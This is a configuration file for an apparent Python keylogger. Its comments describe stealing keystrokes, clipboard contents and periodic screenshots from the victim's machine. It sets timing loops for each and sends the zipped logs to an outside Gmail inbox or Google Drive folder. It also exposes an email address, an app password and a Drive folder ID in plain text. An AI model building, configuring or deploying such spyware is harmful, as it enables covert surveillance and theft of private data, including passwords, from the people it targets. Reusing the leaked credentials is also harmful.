# Select modes of operation for the keylogger.
# Onpress steals key inputs.
# Clipboard steals clipboard contents.
# Screen Capture screenshots the user's screen.
ONPRESS_CHECKER = True
CLIPBOARD_CHECKER = True
SCREEN_CAPTURE = True


# Select delivery mode for the logs.
# Email mode emails the zip file directly  to your inbox.
# Drive mode uploads the zip file to google drive. 
EMAIL_MODE = False
DRIVE_MODE = True


# Set the increments at which each thread will run.
# Send Loop Time is the rate at which the logs get delivered to the email/google drive.
# Screen Capture Loop Time is the rate at which screenshots of the user's screen are taken.
# Clipboard Loop Time is the rate at which the clipboard will be checked for activity.
# All times are in SECONDS.
SEND_LOOP_TIME = 60
SCREEN_CAPTURE_LOOP_TIME = 10
CLIPBOARD_LOOP_TIME = 5


# Input the details for the delivery email to which the files will be delivered.
# Note that the password is the APP PASSWORD (not the real password) for the email.
# See README.md for more details.
EMAIL = "jeffliu59programming@gmail.com"
PASSWORD = "gsgc pwss ccra qend"


# The folder ID for google drive delivery.
# See README.md for more details.
FOLDER_ID = '1M-_j9gM3w1nTX4FeFVJxTSfsrSTv285h'


# Parameters for Google Drive delivery.
# DO NOT EDIT
# DO NOT EDIT
# DO NOT EDIT
SCOPES = ['https://www.googleapis.com/auth/drive.file']
CREDENTIALS_FILE = 'credentials.json'
TOKEN_FILE = 'token.pickle'